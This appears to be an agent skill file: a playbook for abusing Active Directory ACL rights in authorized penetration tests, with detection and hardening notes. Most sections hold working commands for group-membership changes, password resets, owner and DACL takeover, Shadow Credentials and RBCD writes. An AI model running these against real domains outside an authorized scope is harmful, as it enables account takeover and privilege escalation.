---
name: ad-acl-abuse
description: >
  Active Directory ACL/ACE enumeration and controlled abuse for authorized
  internal assessments: security descriptors, BloodHound ACL edge validation,
  PowerView/BloodyAD/Impacket workflows, GenericAll, GenericWrite, WriteDACL,
  WriteOwner, AddMember, ForceChangePassword, Shadow Credentials, RBCD,
  BadSuccessor awareness, reversible proof, cleanup, evidence, and mitigations.
  Triggers: AD ACL abuse, ACE abuse, GenericAll, GenericWrite, WriteDACL,
  WriteOwner, AddMember, ForceChangePassword, msDS-KeyCredentialLink, Shadow
  Credentials, RBCD, msDS-AllowedToActOnBehalfOfOtherIdentity, BadSuccessor.
version: 1.0.0
action_class: active_attack
gate_required: soft
maturity_level: practical_v1
review_status: peer_reviewed
---
# AD ACL Abuse

> Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed.

## Philosophy
Active Directory ACL abuse is a **directory write discipline**, not a bag of one-liners. A single ACE can reset a password, add a group member, grant replication rights, write a Shadow Credential, set RBCD, or create persistence if left behind.
Operator rules:
1. **Authorized internal only.** Stay inside the RoE domain, accounts, hosts, and time window.
2. **Read before write.** Resolve source SID, target DN, object class, ACE GUID, inheritance, and impact first.
3. **Prefer reversible proofs.** Temporary membership, temporary ACEs, or benign attribute markers beat destructive proof.
4. **No persistence without approval.** Do not leave added ACEs, owners, SPNs, scripts, RBCD, Shadow Credentials, dMSA links, or group memberships.
5. **Route high-risk follow-on.** DCSync, ADCS, delegation S4U, ticket forgery, and GPO code execution need technique-specific approval.
Use after `ad-methodology-enum` and `ad-bloodhound-attack-paths` identify candidate ACL edges.
---
## Phase 0 — Scope and Evidence Folder
```bash
mkdir -p ~/engagements/<CLIENT>/ad-acl/{raw,evidence,prestate,cleanup,notes}
cd ~/engagements/<CLIENT>/ad-acl
printf '%s\n' "domain=<DOMAIN.FQDN>" "dc=<DC_FQDN_OR_IP>" \
  "base_dn=<DC=corp,DC=local>" "operator=<DOMAIN\\USER>" \
  "date_utc=$(date -u +%FT%TZ)" | tee notes/context.txt
```
Confirm before any write: target object, source principal, objective, allowed abuse type, rollback owner, maintenance window, and whether password resets, Shadow Credentials, RBCD, or GPO edits are explicitly allowed. Default: **no production service-account password resets**.
---
## Phase 1 — Interpret the Right
| Right / edge | Meaning | Reversible proof | Escalation risk |
|---|---|---|---|
| `GenericAll` | Full object control | Temporary member/ACE | Password reset, group control, Shadow Creds, RBCD |
| `GenericWrite` | Write many attributes | Temporary `description` marker | SPN staging, scriptPath, Shadow Creds, RBCD |
| `WriteDACL` | Can edit DACL | Add/remove temporary ACE | Grant `GenericAll`, DCSync, template/GPO control |
| `WriteOwner` | Can change owner | Owner to self, restore | Combine with WriteDACL to take over |
| `AddMember` / `WriteMembers` | Can alter group membership | Add/remove operator | Privileged group escalation |
| `ForceChangePassword` | Reset user password | Test account only | Account takeover and outage |
| `msDS-KeyCredentialLink` write | Add key-trust credential | Certipy shadow with cleanup | PKINIT takeover, persistence-like |
| `msDS-AllowedToActOnBehalfOfOtherIdentity` write | Set RBCD descriptor | Read/write/remove specific SID | S4U impersonation to target service |
Security descriptors contain owner, DACL, SACL, and ACEs. SDDL ACE strings encode type, flags, rights, object GUID, inherited object GUID, and account SID; always resolve GUIDs/SIDs before reporting impact.
---
## Phase 2 — Validate the Candidate ACE
### PowerView
```powershell
. .\PowerView.ps1
$Target = '<TARGET_USER_GROUP_COMPUTER_OR_DN>'
$Principal = '<DOMAIN\USER_OR_GROUP>'
$Sid = Convert-NameToSid $Principal
Get-DomainObject -Identity $Target -Properties distinguishedname,objectsid,objectclass,admincount |
  Tee-Object evidence\target_object.txt
Get-DomainObjectAcl -Identity $Target -ResolveGUIDs |
  Tee-Object raw\target_acl_full.txt
Get-DomainObjectAcl -Identity $Target -ResolveGUIDs |
  ? { $_.SecurityIdentifier -eq $Sid -or $_.IdentityReference -like "*$($Principal.Split('\\')[-1])*" } |
  Select ObjectDN,IdentityReference,SecurityIdentifier,ActiveDirectoryRights,ObjectAceType,AceType,IsInherited |
  Tee-Object evidence\target_acl_principal.txt
```
### Linux
```bash
ldapsearch -LLL -H ldap://<DC_FQDN> -D '<DOMAIN>\<USER>' -W \
  -b '<TARGET_DN>' -s base objectClass adminCount member nTSecurityDescriptor \
  | tee raw/target_sd.ldif
bloodyAD --host <DC_FQDN> -d <DOMAIN.FQDN> -u '<USER>' -p '<PASSWORD>' \
  get object '<TARGET_NAME_OR_DN>' --attr distinguishedName,objectSid,member,adminCount \
  | tee evidence/target_object_bloodyad.txt
```
If BloodHound produced the edge, export path JSON/screenshot and validate the exact ACE manually; graph data can be stale or over-broad.
---
## Phase 3 — Enumerate Interesting ACLs at Scale
```powershell
. .\PowerView.ps1
Find-InterestingDomainAcl -ResolveGUIDs |
  ? { $_.ActiveDirectoryRights -match 'GenericAll|GenericWrite|WriteDacl|WriteOwner|WriteProperty|ExtendedRight' } |
  Select ObjectDN,IdentityReference,SecurityIdentifier,ActiveDirectoryRights,ObjectAceType,IsInherited |
  Export-Csv raw\interesting_acls.csv -NoTypeInformation
Get-DomainObjectAcl -LDAPFilter '(objectCategory=groupPolicyContainer)' -ResolveGUIDs |
  ? { ($_.SecurityIdentifier -match '^S-1-5-.*-[1-9]\d{3,}$') -and
      ($_.ActiveDirectoryRights -match 'WriteProperty|GenericAll|GenericWrite|WriteDacl|WriteOwner') } |
  Tee-Object evidence\writable_gpos.txt
```
```cypher
MATCH p=(a)-[r:GenericAll|GenericWrite|WriteDacl|WriteOwner|AddMember|ForceChangePassword]->(b)
WHERE a.owned = true RETURN p LIMIT 100
MATCH p=(a)-[r:AddKeyCredentialLink|AllowedToAct]->(b)
WHERE a.owned = true RETURN p LIMIT 50
```
Prioritize reversible, low-impact targets first. Treat Tier-0 groups, domain root, DC computer objects, GPOs, ADCS templates, and identity-sync accounts as high risk.
---
## Phase 4 — AddMember / GenericWrite on Group
Use the smallest possible membership proof; avoid Domain Admins unless explicitly required.
```powershell
. .\PowerView.ps1
$Group = '<TARGET_GROUP>'; $User = '<OPERATOR_USER>'
Get-DomainGroupMember -Identity $Group | Select MemberName,MemberSID |
  Tee-Object prestate\group_members_before.txt
Add-DomainGroupMember -Identity $Group -Members $User -Verbose
Get-DomainGroupMember -Identity $Group | Select MemberName,MemberSID |
  Tee-Object evidence\group_members_after_add.txt
Remove-DomainGroupMember -Identity $Group -Members $User -Verbose
Get-DomainGroupMember -Identity $Group | Select MemberName,MemberSID |
  Tee-Object cleanup\group_members_after_remove.txt
```
```bash
net rpc group members "<GROUP_NAME>" -U '<DOMAIN>/<USER>%<PASSWORD>' -S <DC_FQDN> | tee prestate/group_members_before.txt
net rpc group addmem "<GROUP_NAME>" '<USER_TO_ADD>' -U '<DOMAIN>/<USER>%<PASSWORD>' -S <DC_FQDN>
net rpc group delmem "<GROUP_NAME>" '<USER_TO_ADD>' -U '<DOMAIN>/<USER>%<PASSWORD>' -S <DC_FQDN>
```
---
## Phase 5 — ForceChangePassword / GenericAll on User
Password reset is disruptive and should normally be limited to a designated test account or maintenance window.
```powershell
. .\PowerView.ps1
$TargetUser = '<TARGET_USER>'
Get-DomainUser -Identity $TargetUser -Properties pwdLastSet,lastLogonTimestamp,servicePrincipalName,userAccountControl |
  Tee-Object prestate\user_before_password_reset.txt
$NewPass = ConvertTo-SecureString '<APPROVED_TEMP_PASSWORD>' -AsPlainText -Force
Set-DomainUserPassword -Identity $TargetUser -AccountPassword $NewPass -Verbose
Get-DomainUser -Identity $TargetUser -Properties pwdLastSet,userAccountControl |
  Tee-Object evidence\user_after_password_reset.txt
```
```bash
rpcclient -U '<DOMAIN>/<USER>%<PASSWORD>' <DC_FQDN> -c "setuserinfo2 <TARGET_USER> 23 '<APPROVED_TEMP_PASSWORD>'"
net rpc password <TARGET_USER> '<APPROVED_TEMP_PASSWORD>' -U '<DOMAIN>/<USER>%<PASSWORD>' -S <DC_FQDN>
```
Do not reset accounts with SPNs, scheduled tasks, database services, backup, CA, DC, or identity-sync use without explicit outage acceptance.
---
## Phase 6 — WriteOwner and WriteDACL Takeover
Record and restore both owner and DACL. If you only have `WriteOwner`, change owner to yourself, add the minimum ACE, perform the approved proof, then remove the ACE and restore the owner.
```powershell
. .\PowerView.ps1
$Target = '<TARGET_OBJECT_OR_DN>'; $Principal = '<DOMAIN\USER_OR_GROUP>'
Get-DomainObjectOwner -Identity $Target | Tee-Object prestate\owner_before.txt
Get-DomainObjectAcl -Identity $Target -ResolveGUIDs | Tee-Object prestate\acl_before.txt
Set-DomainObjectOwner -Identity $Target -OwnerIdentity $Principal -Verbose
Add-DomainObjectAcl -TargetIdentity $Target -PrincipalIdentity $Principal -Rights All -Verbose
Get-DomainObjectAcl -Identity $Target -ResolveGUIDs |
  ? { $_.IdentityReference -like "*$($Principal.Split('\\')[-1])*" } |
  Tee-Object evidence\temporary_genericall_ace.txt
Remove-DomainObjectAcl -TargetIdentity $Target -PrincipalIdentity $Principal -Rights All -Verbose
Set-DomainObjectOwner -Identity $Target -OwnerIdentity '<ORIGINAL_OWNER>' -Verbose
```
If cleanup fails, stop and restore from saved pre-state with ADUC/ADSIEdit/PowerShell; do not stack new ACEs trying to repair blindly.
---
## Phase 7 — GenericWrite Attribute Proof
GenericWrite impact is object-specific. Prefer a harmless attribute marker; avoid SPN, UAC, scriptPath, and logon script changes unless the objective requires them.
```powershell
. .\PowerView.ps1
$Target = '<TARGET_USER_OR_COMPUTER>'
Get-DomainObject -Identity $Target -Properties description,servicePrincipalName,scriptPath,msDS-KeyCredentialLink |
  Tee-Object prestate\attrs_before.txt
Set-DomainObject -Identity $Target -Set @{description='ACL validation <CASE-ID> <UTC>'} -Verbose
Get-DomainObject -Identity $Target -Properties description | Tee-Object evidence\description_marker.txt
Set-DomainObject -Identity $Target -Clear description -Verbose
```
Targeted Kerberoast, AS-REP roast toggle, and logon-script execution route to credential/execution skills and require original multi-valued attributes to be preserved exactly.
---
## Phase 8 — Shadow Credentials and RBCD Links
Shadow Credentials write `msDS-KeyCredentialLink`; RBCD writes `msDS-AllowedToActOnBehalfOfOtherIdentity`. Both are powerful and persistence-like if left behind.
```bash
certipy account -u '<USER>@<DOMAIN.FQDN>' -p '<PASSWORD>' -dc-ip <DC_IP> \
  -user '<TARGET_ACCOUNT>' read | tee prestate/shadow_target_before.txt
certipy shadow auto '<DOMAIN.FQDN>/<USER>:<PASSWORD>@<DC_FQDN>' \
  -account '<TARGET_ACCOUNT>' | tee evidence/certipy_shadow_auto.txt
certipy account -u '<USER>@<DOMAIN.FQDN>' -p '<PASSWORD>' -dc-ip <DC_IP> \
  -user '<TARGET_ACCOUNT>' read | tee cleanup/shadow_target_after.txt
```
```bash
impacket-rbcd -delegate-to '<TARGET_COMPUTER>$' -action read '<DOMAIN.FQDN>/<USER>:<PASSWORD>' | tee prestate/rbcd_before.txt
impacket-rbcd -delegate-to '<TARGET_COMPUTER>$' -delegate-from '<CONTROLLED_COMPUTER>$' \
  -dc-ip <DC_IP> -action write '<DOMAIN.FQDN>/<USER>:<PASSWORD>' | tee evidence/rbcd_write.txt
impacket-rbcd -delegate-to '<TARGET_COMPUTER>$' -delegate-from '<CONTROLLED_COMPUTER>$' \
  -action remove '<DOMAIN.FQDN>/<USER>:<PASSWORD>' | tee cleanup/rbcd_remove.txt
```
Use LDAPS (`-use-ldaps`) where required. Remove only your DeviceID/SID and never overwrite legitimate RBCD or KeyCredentialLink values. Full S4U exploitation routes to `ad-delegation-abuse`.
---
## Phase 9 — BadSuccessor and dMSA Awareness
BadSuccessor abuses Windows Server 2025 dMSA migration attributes (`msDS-ManagedAccountPrecededByLink`, `msDS-DelegatedMSAState`) when an operator can create/write dMSA objects in an OU. Treat as high-risk credential and privilege escalation; default to discovery only.
```powershell
Get-ADObject -LDAPFilter '(objectClass=msDS-DelegatedManagedServiceAccount)' \
  -Properties msDS-ManagedAccountPrecededByLink,msDS-DelegatedMSAState,msDS-GroupMSAMembership |
  Tee-Object evidence\dmsa_objects.txt
Get-DomainObjectAcl -SearchBase '<OU_DN>' -ResolveGUIDs |
  ? { $_.ActiveDirectoryRights -match 'CreateChild|GenericAll|GenericWrite|WriteDacl|WriteOwner|WriteProperty' } |
  Tee-Object evidence\ou_dmsa_relevant_acls.txt
```
Do not create fake migrations or request dMSA tickets outside an explicitly approved lab or production test plan.
---
## Phase 10 — Tier-0, GPO, and Domain Root Routing
```powershell
# Writable GPO blast radius before any action
$GpoGuid = '<GPO_GUID>'
Get-DomainGPO -Identity $GpoGuid | Tee-Object evidence\gpo_identity.txt
Get-DomainOU -GPLink $GpoGuid | Tee-Object evidence\gpo_linked_ous.txt
Get-DomainOU -GPLink $GpoGuid | % { Get-DomainComputer -SearchBase $_.distinguishedname } |
  Select DNSHostName,OperatingSystem | Tee-Object evidence\gpo_affected_computers.txt
# Domain root replication-related rights; exploitation routes to ad-dcsync-replication
Get-DomainObjectAcl -Identity '<BASE_DN>' -ResolveGUIDs |
  ? { $_.ObjectAceType -match 'replication-get|DS-Replication' -or $_.ActiveDirectoryRights -match 'GenericAll|WriteDacl' } |
  Tee-Object evidence\domain_root_replication_acls.txt
```
GPO tasks, SYSVOL script poisoning, DCSync ACEs, and ADCS template changes are not default ACL proofs. Route them to the appropriate skill with stricter approval.
---
## Phase 11 — Cleanup and Evidence Package
```bash
find ~/engagements/<CLIENT>/ad-acl -maxdepth 4 -type f -print0 | xargs -0 sha256sum \
  | tee evidence/artifact_sha256s.txt
```
```markdown
### ACL-001: <SOURCE> had <RIGHT> over <TARGET>
- Scope approval: <ticket/statement>
- Source SID / target DN: <SID> / <DN>
- Pre-state: prestate/<file>
- Action: <read-only | temp member | temp ACE | password reset | shadow | rbcd>
- Proof: evidence/<file>
- Cleanup: cleanup/<file>
- Recommendation: remove ACE, tier admin groups, review owner/AdminSDHolder, monitor attribute
```
Cleanup checklist: remove temporary group members; remove temporary ACEs; restore original owner; restore/clear edited attributes; confirm no unexpected `msDS-KeyCredentialLink` or RBCD entries remain; remove staged tools according to RoE.
## MITRE ATT&CK Mapping
- **TA0007 — Discovery**: T1087.002 Domain Account; T1069.002 Domain Groups; T1482 Domain Trust Discovery; T1615 Group Policy Discovery.
- **TA0004 — Privilege Escalation**: T1098 Account Manipulation; T1484.001 Domain Policy Modification when GPOs are abused.
- **TA0003 — Persistence** *(avoid unless explicitly approved)*: T1098 Account Manipulation; T1136.002 Domain Account.
- **TA0006 — Credential Access**: T1558.003 Kerberoasting; T1558.004 AS-REP Roasting; T1003.006 DCSync when ACLs enable replication.
- **TA0008 — Lateral Movement**: T1550.003 Pass the Ticket; T1021.006 WinRM may follow RBCD/Shadow Credential proof.
## Pitfalls
- Trusting BloodHound without validating SID, ACE, inheritance, and object class.
- Confusing `GenericWrite` with `WriteDACL`; not all writes can grant control.
- Missing AdminSDHolder/adminCount behavior on protected objects.
- Resetting service-account passwords and causing outages.
- Clearing whole multi-valued attributes instead of removing only your value.
- Leaving owner changed after a WriteOwner proof.
- Treating Shadow Credentials as harmless because the password did not change.
- Overwriting legitimate RBCD descriptors.
- Performing GPO code execution or DCSync when only ACL validation was approved.
## OPSEC Notes
- LDAP ACL enumeration is visible on DCs; broad `Find-InterestingDomainAcl` sweeps can be high-volume.
- Directory writes generate replication metadata and often events such as 4728/4729, 4738, 4742, 4670, and 5136.
- PowerView, Certipy, BloodyAD, Impacket, and SharpGPOAbuse are commonly detected; coordinate rather than bypass controls.
- Password resets, privileged group changes, and GPO edits may trigger IAM/PAM/SOC workflows immediately.
- Redact passwords, hashes, PFX files, TGTs, and private keys; store sensitive artifacts encrypted.
## Detection Note (Blue Team)
Defenders can detect this workflow by correlating LDAP/ADWS ACL enumeration, `nTSecurityDescriptor` reads, group membership changes, owner/DACL modifications, password resets, `msDS-KeyCredentialLink` writes, `msDS-AllowedToActOnBehalfOfOtherIdentity` writes, SPN/UAC/scriptPath edits, dMSA migration attribute changes, and follow-on PKINIT/S4U/TGS activity from unusual hosts.
Hardening priorities: remove stale delegated ACEs, tier administrative groups, protect Tier-0 objects, audit OU/GPO/template/domain-root ACLs, restrict machine account creation, monitor KeyCredentialLink/RBCD/dMSA attributes, require change control for privileged group membership, and periodically run BloodHound plus manual ACL review.
